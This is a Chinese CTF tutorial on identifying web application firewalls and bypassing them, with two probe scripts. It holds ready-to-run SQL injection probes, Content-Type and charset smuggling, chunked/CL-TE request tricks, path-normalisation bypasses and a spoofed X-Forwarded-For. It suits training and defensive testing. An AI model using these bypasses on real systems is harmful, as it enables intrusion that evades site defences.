---
title: CTF Web - 通用 WAF 指纹识别与跨注入类型绕过
categories: ["web"]
topics:
  - 拦截页与响应头指纹判读
  - 云 WAF 厂商判别（阿里云盾 / 腾讯云 / Cloudflare / AWS WAF / ModSecurity）
  - OWASP CRS 规则 id 反推与异常分阈值
  - Content-Type 与请求体解析差异绕过
  - 路径规范化与反向代理链路差异
  - 先确认「是否真被拦」的三基线法
signals:
  - 403/405/406 拦截页
  - "Server: cloudflare"
  - "Set-Cookie: acw_tc"
  - "x-amzn-waf-action"
  - ModSecurity 响应头与错误页
  - "content-type: multipart/form-data"
load_when: 目标对所有可疑请求统一返回 403/405/406/202 或自定义拦截页，需要判断是哪一层在拦截、规则强度如何，以及应用跨注入类型通用的编码/传输/路径绕过手法时加载。
---
# 通用 WAF 指纹识别与跨注入类型绕过

> **适用版本**: OWASP CRS 3.3.x / 4.x（4.32.0-dev 实测）、ModSecurity v2.9 / v3、AWS WAF（CAPTCHA/Challenge 动作）、Cloudflare、阿里云盾、nginx 1.24 / Apache httpd 2.4 / Tomcat 10
> **最后更新**: 2026-12-06
> **覆盖**: 三层判别、厂商指纹、响应码语义、CRS 规则 id 反推、Content-Type 切换、chunked 分片、编码与字符集走私、路径规范化、三基线确认法
> **参考**: 见文末「参考来源」

**目录**：[识别与 Triage](#识别与-triage) · [核心知识点](#核心知识点) · [攻击链与解题流程](#攻击链与解题流程) · [常见变体与绕过](#常见变体与绕过) · [工具与脚本模板](#工具与脚本模板) · [易错点与验证](#易错点与验证) · [进阶方向](#进阶方向) · [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 同一 payload 放 `?id=` 403、放 JSON body 200——拦截认「参数位置」而非 payload 语义。
- 拦截页带 `Request ID`、`rule id`、`942100`、厂商 logo——直接泄露规则集与版本。
- 只拦 `curl` 默认 UA、换浏览器 UA 就过——规则里有 scanner 特征（CRS 913xxx）。
- 直连源站 IP（`curl --resolve`）能过、走域名不能过——拦截在 CDN/边缘层。
- 带 `Accept: text/html` 回 JS 挑战页、不带时回空 202/405——云 WAF 的 Challenge/CAPTCHA 动作。

### 5 分钟检查清单

```bash
T=http://target
curl -sS -D- -o /dev/null "$T/"                                   # 1) 响应头
for q in 'id=1' "id=1'" 'id=1%20and%201=1' 'id=<script>'; do      # 2) 三基线
  curl -sS -o /dev/null -w "%{http_code} %{size_download} %{time_total}  $q\n" "$T/?$q"; done
curl -sS -o /dev/null -w "json %{http_code}\n" -X POST "$T/" -H 'Content-Type: application/json' -d '{"id":"1\u0027"}'  # 3) 换位置
curl -sS -o /dev/null -w "xff  %{http_code}\n" -H 'X-Forwarded-For: 127.0.0.1' "$T/?id=1'"                              # 4) 内网白名单
for p in '/admin' '/admin/..;/' '/admin;/' '/%2e/admin' '//admin'; do                                                   # 5) 路径
  curl -sS -o /dev/null -w "%{http_code}  $p\n" --path-as-is "$T$p"; done
curl -sS -o /dev/null -w "origin %{http_code}\n" --resolve target:80:1.2.3.4 "$T/?id=1'"   # 6) 直连源站
wafw00f -a "$T"                                                                            # 7) 厂商探测
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 403 + 拦截页含 `ModSecurity` / `rule id` / `reference` | ModSecurity + CRS，拦截页可反推规则号 |
| 403/405 + `Server: cloudflare` + `cf-ray` + `__cf_bm` | Cloudflare 边缘，先解决挑战 Cookie |
| 405 + `x-amzn-waf-action: captcha` | AWS WAF CAPTCHA 动作，非浏览器客户端也不给过 |
| 202 + `x-amzn-waf-action: challenge` | AWS WAF Challenge 动作，需执行 JS 挑战脚本 |
| Set-Cookie 含 `acw_tc` / `acw_sc__v2` | 阿里云盾，风控 Cookie 缺失即触发挑战 |
| payload 放 query 拦、放 JSON body 不拦 | WAF 未解析该 Content-Type 的 body（解析差异） |
| 直接连 IP 放行、域名拦截 | 拦截在 CDN/边缘层，源站本身无防护 |

## 核心知识点

### 三层判别模型：先分层，再谈绕过

1. **边缘层**（CDN/云 WAF）：看得到 TLS 指纹、UA、URL、Cookie；通常**不全量解析 body**（尤其 multipart/chunked）。
2. **反向代理层**（nginx/Apache/Tomcat）：负责路径规范化、`Content-Length` 处理、方法白名单——这里的问题多是「解析差异」而非「规则命中」。
3. **应用层**：返回业务错误（JSON error、500）而不是拦截页。

口诀：**看响应码 + 看拦截页归属 + 看直连源站是否还拦**。三者不一致处就是绕过点。

### 指纹总表（响应头 / Cookie / 响应体）

| 指纹位置 | 特征值 | 归属 | 备注 |
| --- | --- | --- | --- |
| 响应头 | `x-amzn-waf-action: challenge` | AWS WAF Challenge | 状态码 **202**（已验证） |
| 响应头 | `x-amzn-waf-action: captcha` | AWS WAF CAPTCHA | 状态码 **405**（已验证） |
| `Server` + 头 | `cloudflare` / `cf-ray` | Cloudflare | `cf-ray` 含数据中心与请求 id |
| Set-Cookie | `cf_clearance` / `__cf_bm` | Cloudflare | 前者绑 UA+IP |
| Set-Cookie | `acw_tc` / `acw_sc__v2` | 阿里云盾 | 失效即挑战（需实测） |
| 响应体 | 错误页含 `errors.aliyun.com` + `Request ID` | 阿里云盾 | 含请求 id |
| 响应头 | `X-Sucuri-ID` / `X-Cache: Sucuri` | Sucuri | 免费版也加 |
| 错误页 | `Not Acceptable!` + `Mod_Security` | ModSecurity | 老配置 `status:406`，CRS 4.x 默认 403 |

AWS WAF 的 Challenge/CAPTCHA 响应统一附 CORS 头（`access-control-allow-origin: *`、`access-control-max-age: 86400`、`access-control-expose-headers: x-amzn-waf-action`），这组头几乎可单独定厂。

### 响应码语义

- **403**：最常见，规则命中后 `deny`；CRS 4.x 的 `block` 动作落到 403。
- **405**：AWS WAF CAPTCHA 动作；或反代/主机层方法白名单。看 `Allow` 与 `x-amzn-waf-action` 区分。
- **406**：老版 ModSecurity 的 `SecDefaultAction ... status:406`；也可能是应用内容协商失败。
- **202**：AWS WAF Challenge 动作，不是「请求成功」而是「先过挑战」。
- **501**：多见于自研模块/主机防护；**200 但响应体变短**则是静默丢弃，必须靠长度基线才看得出。

### CRS 规则 id 反推（识别价值）

| id 段 | 类别 | 代表规则 |
| --- | --- | --- |
| 901xxx–905xxx | 初始化 / 异常分阈值 | 入站阈值默认 PL1 = 5 |
| 911xxx / 913xxx | 方法限制 / scanner 检测 | 拦 sqlmap 的 UA 与路径 |
| 920xxx / 921xxx / 922xxx | 协议强制 / 协议攻击 / multipart | 缺 Host、重复 CL、畸形 boundary |
| 930xxx / 931xxx | LFI / RFI | `../`、`php://`、远程包含 |
| 932xxx / 933xxx / 934xxx | RCE / PHP / Node 注入 | 命令拼接、原型链 gadget |
| 941xxx / 942xxx / 943xxx | XSS / SQLi / 会话固定 | 见下 |

942 段实测要点（`rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf`，4.32.0-dev）：**942100** = `@detectSQLi`（libinjection），msg `SQL Injection Attack Detected via libinjection`，`paranoia-level/1`，动作 `block`，并 `setvar:'tx.inbound_anomaly_score_pl1=+%{tx.critical_anomaly_score}'`；**942101** 同规则查 `REQUEST_BASENAME|REQUEST_FILENAME`（PL2）；942160 `sleep()`/`benchmark()`；942220 整数溢出魔法数（含 `2.2250738585072011e-308`）；942270 `union.*?select.*?from`；942280 `pg_sleep`/`waitfor delay`；942290 MongoDB 运算符；942420/942430 特殊字符计数异常；942520/942521/942522 认证绕过。PL1–4 分段由 942011/942012/942015…942018 的 `skipAfter` 控制——默认 PL1 站点上 PL2+ 规则根本不生效。

```
SecRule REQUEST_COOKIES|REQUEST_COOKIES_NAMES|ARGS_NAMES|ARGS|XML:/* "@detectSQLi" \
  "id:942100,phase:2,block,capture,t:none,t:utf8toUnicode,t:urlDecodeUni,t:removeNulls,\
   msg:'SQL Injection Attack Detected via libinjection',tag:'paranoia-level/1'"
```

**这条 `t:` 变换链就是绕过面本身**：`urlDecodeUni` 只解一次 → 双编码可过；`utf8toUnicode` 处理不了 overlong；`removeNulls` 说明 `%00` 会被吃但留痕。

### 绕过面 1：Content-Type 与请求体解析差异

WAF 与后端**各自**按 Content-Type 选解析器，选得不一致就是缺口：`x-www-form-urlencoded` 解析最全；`multipart/form-data` 很多产品只取 `filename=` 做文件检测，**不逐字段查注入**；`application/json` 不少边缘产品直接跳过；`text/plain` 几乎不解析 body，但若框架 `consumes` 宽松或有 `type: '*/*'`，仍会按 form 二次解析。

经典组合：**声明 A、解析 B**——`Content-Type: application/json`（让 WAF 走 JSON 分支）+ body 写 `id=1' or 1=1-- -`（form 语法）。

### 绕过面 2：传输层

- **chunked 分片**：关键字拆到不同 chunk，撑破 WAF 缓冲上限（常见 8KB–128KB）后放行或只查前缀。
- **`CL` 与 `TE` 并存**：前端按 `Content-Length` 截断、后端按 `Transfer-Encoding` 分块，注入藏在被截断的尾部。
- **HPP**：`?id=1&id=<payload>`，WAF 取第一个、后端取最后一个。
- **超长 body**：大量合法填充后再发 payload，命中检查上限；**HTTP/1.0** 则常用于关掉 body 检查。

### 绕过面 3：编码与字符集

- **overlong UTF-8**：`%C0%A7` 解成 `'`，WAF 按规范判非法序列而放行；**全角** `＇`（U+FF07）在后端做 NFKC 时还原。
- **charset 走私**：`charset=utf-16` / `ibm037`，WAF 按 UTF-8 看乱码，后端按声明解码还原 payload；**BOM**（`\xEF\xBB\xBF`、UTF-16 BOM）绕过「首字符必须是 `{`」类检查。
- **双重编码** `%2527`；**`%u0027`** 仅 IIS/旧 ASP 栈有效，其他栈白试。

### 绕过面 4：路径规范化差异

前端与后端对同一路径的「归一化时机」不同：`/admin/..;/`（Tomcat 先剥 `;` 再做点段折叠）、`/%2e/admin`、`/%2fadmin`、`//admin`、`/./admin`、`/Admin`。Tomcat 的 `allowEncodedSlash` / `encodedSolidusHandling`（Connector 配置）决定是否放行编码斜杠。**测试必须加 `curl --path-as-is`**，否则 curl 自己就把 `..` 折叠了。

### 方法论：三基线法

1. **正常基线** `?id=1`：记录 `http_code / size_download / time_total`。
2. **无害怪值** `?id=1'`：码与长度**完全等于基线** → 该路径没被检查（不是绕过，是没防护）。
3. **真 payload** `?id=1 and 1=1-- -`：长度变但码不变 → 多半是应用转义，不是 WAF。

判定：`码变 + 长度变 + 时间相近` = 规则命中；`码不变 + 长度突降` = 静默丢弃；`时间显著变长` = 限流或后端慢查询。

## 攻击链与解题流程

### Step 1 打指纹：确认拦截层与厂商

**目的**：拿到 `Server`/`Set-Cookie`/自定义头，避免对错层做绕过。

**命令**：

```bash
curl -sS -D- -o /dev/null http://target/
curl -sS -D- -o /dev/null "http://target/?id=1'"
nmap -p80,443 --script http-headers,ssl-cert target
```

**失败分支**：
- 响应头被全部剔除——改用拦截页 HTML 特征与 `OPTIONS *` 行为差异判断。
- 有 CDN 但无厂商特征——用 `X-Forwarded-For: 127.0.0.1` 与直连源站对比，看是否只有边缘拦。

### Step 2 三基线：区分「拦截 / 静默丢弃 / 没防护」

**目的**：把码/长度/时间三元组固定下来，后续变化才能归因。

**命令**：

```bash
for q in 'id=1' "id=1'" 'id=1%20and%201=1' 'id=1%20union%20select%201'; do
  curl -sS -o /dev/null -w "%{http_code} %{size_download} %{time_total}\t$q\n" "http://target/?$q"; done
```

**失败分支**：
- 四组完全一致且都在 0.1s 内——该参数不经 WAF，直接进入注入探测。
- 全部 302 到 `/login`——先解决认证，拦截判定无效。

### Step 3 读拦截页，反推规则集

**目的**：从拦截页挖出规则 id、`Request ID`、`reference`，判断规则集与 paranoia level。

**命令**：

```bash
curl -sS "http://target/?id=1'%20and%20sleep(1)--%20-" -o block.html
grep -Eio 'modsecurity|942[0-9]{3}|rule[ _]?id[^<]{0,40}|sucuri|aliyun|cloudflare' block.html
```

**失败分支**：
- 通用 403 无任何 id——改规则二分：单测 `union select`、`sleep(`、`information_schema`，判定是关键字黑名单还是 libinjection。

### Step 4 换位置换类型：找 WAF 不解析的通道

**目的**：利用 Content-Type/位置差异让 payload 落进盲区。

**命令**：

```bash
P="1' and 1=1-- -"
curl -sS -o /dev/null -w "form  %{http_code}\n" -X POST http://target/ --data-urlencode "id=$P"
curl -sS -o /dev/null -w "multi %{http_code}\n" -X POST http://target/ -F "id=$P"
curl -sS -o /dev/null -w "json  %{http_code}\n" -X POST http://target/ -H 'Content-Type: application/json' --data-binary "{\"id\":\"$P\"}"
curl -sS -o /dev/null -w "plain %{http_code}\n" -X POST http://target/ -H 'Content-Type: text/plain' --data-binary "id=$P"
```

**失败分支**：
- 四种都 403——WAF 全量解析，转编码层。
- 只有 `plain` 过但应用 400——配合声明与真实解析器做二次解析差。

### Step 5 编码与传输层：charset 走私 / 分块

**目的**：让 WAF 看到乱码或只看到前缀，而后端得到完整 payload。

**命令**：

```bash
python3 -c "print('id=1\u0027 or 1=1-- -'.encode('utf-16'))" > u16.bin
curl -sS -o /dev/null -w "u16   %{http_code}\n" -X POST http://target/ \
  -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-16' --data-binary @u16.bin
curl -sS -o /dev/null -w "overl %{http_code}\n" "http://target/?id=1%C0%A7"
```

**失败分支**：
- 后端无视 `charset` 一律 UTF-8——先用 `id=abc` 探针验证是否真按 charset 解码，否则整条路是错觉。
- 400/411（分块场景）——前端严格校验分块语法，改「大 body 前缀填充」。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| Content-Type 切 multipart | 边缘只对 urlencoded 做字段级检测 | `-F "id=payload"`，值原样进 `$_POST` |
| 声明 JSON、发 form 语法 | 应用 `consumes` 宽松或有 `type: '*/*'` | WAF 走 JSON 分支、后端走 form 解析 |
| HPP 参数双写 | WAF 与后端取值下标不同 | `?id=1&id=<payload>`，先定取首/取末 |
| chunked 分片 | WAF 有 body 缓冲上限 | 关键字拆块，末块 `0\r\n\r\n` |
| `CL` + `TE` 并存 | 前端按 CL、后端按 TE | 注入藏在被截断尾部 |
| charset 走私 | WAF 固定按 UTF-8 解 body | 后端必须真按 `charset` 解码 |
| overlong UTF-8 / 全角 | 字符级黑名单 + 宽松解码/NFKC | `%C0%A7`、`＇`（U+FF07） |
| 伪造 `X-Forwarded-For: 127.0.0.1` | 规则含内网 IP 白名单 | 也试 `X-Real-IP`、`X-Client-IP`、`Forwarded` |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.4+ | 手工探测、`--path-as-is`、`--data-binary` | 不加 `--path-as-is` 测不出路径差异 |
| wafw00f | 2.2.0+ | 厂商指纹主动识别 | `-a` 全量探测，扫描流量明显 |
| nmap | 7.94+ | `http-headers`/`ssl-cert` 辅助指纹 | TLS 指纹可辅助区分 CDN |
| ffuf | 2.1.0+ | 路径变体批量对比 `Size` | 用 `-fs` 过滤已知长度 |
| python3 | 3.11+ | 三基线脚本（仅标准库） | 无外部依赖 |

### 脚本 1：三基线 WAF 判定

```python
#!/usr/bin/env python3
# waf_triage.py <base_url> [param]
import sys, ssl, time, urllib.request, urllib.parse
BASE = sys.argv[1].rstrip('/'); PARAM = sys.argv[2] if len(sys.argv) > 2 else 'id'
CTX = ssl._create_unverified_context()
PAY = ['1', "1'", '1%20and%201=1', '1%20union%20select%201', '1%3Bid', '%3Cscript%3E']

def probe(qs):
    req = urllib.request.Request(f"{BASE}/?{qs}", headers={'User-Agent': 'Mozilla/5.0'})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=15, context=CTX) as r: body, code = r.read(), r.status
    except urllib.error.HTTPError as e: body, code = e.read(), e.code
    except Exception as e: return None, 0, 0.0, str(e)
    return code, len(body), round(time.time() - t0, 3), ''

bc, bl, bt, _ = probe(f'{PARAM}=' + PAY[0])
print(f"[baseline] code={bc} len={bl} t={bt}s")
seen = []
for p in PAY[1:]:
    code, ln, t, err = probe(f'{PARAM}=' + p)
    if err: print(f"[skip] {p} -> {err}"); continue
    d = ln - bl
    tag = 'BLOCKED' if code in (403, 405, 406, 202) else 'SILENT-DROP' if d < -200 else 'NO-FILTER' if abs(d) <= 8 else 'DIFF'
    seen.append(tag)
    print(f"{code} len={ln}({d:+d}) t={t}s {tag:12s} <- {urllib.parse.unquote(p)}")
print("VERDICT:", 'likely WAF' if 'BLOCKED' in seen else 'no WAF on this param')
```

### 脚本 2：位置与头部绕过矩阵

```bash
#!/usr/bin/env bash   # bypass_matrix.sh <base_url> [payload]
B="${1:-http://127.0.0.1}"; P="${2:-1' and 1=1-- -}"
r(){ printf '%-8s %s\n' "$1" "$(curl -sS -o /dev/null -w '%{http_code} %{size_download}' --max-time 12 "${@:2}")"; }
r form -X POST "$B/" --data-urlencode "id=$P"; r multi -X POST "$B/" -F "id=$P"
r json -X POST "$B/" -H 'Content-Type: application/json' --data-binary "{\"id\":\"$P\"}"
r plain -X POST "$B/" -H 'Content-Type: text/plain' --data-binary "id=$P"
r cookie -X GET "$B/" -H "Cookie: id=$P"; r xff -X GET "$B/?id=$P" -H 'X-Forwarded-For: 127.0.0.1'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把应用的 403 当 WAF | 完全无害的坏参数也 403 | 三基线：无害怪值与真 payload 码/长度相同 |
| 没加 `--path-as-is` | 所有 `..` 变体都 404 | 加参数重测，对比 `-w '%{url_effective}'` |
| 在 Linux+PHP 栈试 `%u0027` | payload 原样回显 | 先确认栈，`%u` 只对 IIS/旧 ASP 有意义 |
| 以为 202 是成功 | 后续请求全部无效果 | 看 `x-amzn-waf-action`，202 = Challenge |
| 把 405 一律当方法白名单 | 换方法仍 405 | 看 `Allow` 与 `x-amzn-waf-action: captcha` |
| charset 走私后 payload 变乱码 | 400 或参数值不可读 | 先发 `id=abc` 验证后端是否真按 charset 解码 |
| chunked body 混入裸 `\r\n` | 400 Bad Request | 按 RFC 9112 拼块，`xxd` 检查字节 |
| 只测一个参数位置 | 结论「无 WAF」但换 body 就打不动 | 跑脚本 2 的位置矩阵 |

## 进阶方向

1. **规则集指纹化**：拿 942/941/930 的代表 payload 逐条打一发，用响应差异生成「站点规则集 bitmask」，再只发可能通过的变体。
2. **TLS/HTTP2 指纹**：JA3/JA4 与 HTTP/2 SETTINGS 帧顺序比响应头更难伪造，可用于识别边缘产品。
3. **变体笛卡尔积自动搜**：把「编码 × 位置 × Content-Type × 路径」做成组合，用 ffuf `-fs` 差分找「=基线的响应」。
4. **审计宽松解析配置**：`consumes`/`type`/`bodyParser` 的宽配置与自定义解析器（二次解析差的根源）。

## 参考来源

- OWASP CRS 应用攻击规则文件（942 SQLi 段，4.32.0-dev，已读原始规则）— https://raw.githubusercontent.com/coreruleset/coreruleset/main/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf（访问于 2026-12-06）
- OWASP CRS 配置样例（异常分阈值、paranoia level）— https://raw.githubusercontent.com/coreruleset/coreruleset/main/crs-setup.conf.example（访问于 2026-12-06）
- AWS WAF CAPTCHA/Challenge 动作行为（202/405 + `x-amzn-waf-action` + CORS 头）— https://docs.aws.amazon.com/waf/latest/developerguide/waf-captcha-and-challenge-actions.html（访问于 2026-12-06）
- OWASP ModSecurity Core Rule Set 项目页（规则分组与文档入口）— https://owasp.org/www-project-modsecurity-core-rule-set/（访问于 2026-12-06）
- wafw00f：WAF 指纹识别工具与指纹库 — https://github.com/EnableSecurity/wafw00f（访问于 2026-12-06）
- Tomcat HTTP Connector 配置（`allowEncodedSlash` / `encodedSolidusHandling`）— https://tomcat.apache.org/tomcat-10.1-doc/config/http.html（访问于 2026-12-06）
- nginx `location` 匹配与 URI 规范化 — https://nginx.org/en/docs/http/ngx_http_core_module.html（访问于 2026-12-06）
- RFC 9112：HTTP/1.1 消息分帧（chunked 与 Content-Length 语义）— https://www.rfc-editor.org/rfc/rfc9112.html（访问于 2026-12-06）
- OWASP WSTG（输入校验测试方法论）— https://owasp.org/www-project-web-security-testing-guide/（访问于 2026-12-06）

<!-- 边界：SQL 专有关键字级绕过见 web-sqli-waf-bypass.md；重复参数取值差异见 web-http-parameter-pollution.md。 -->
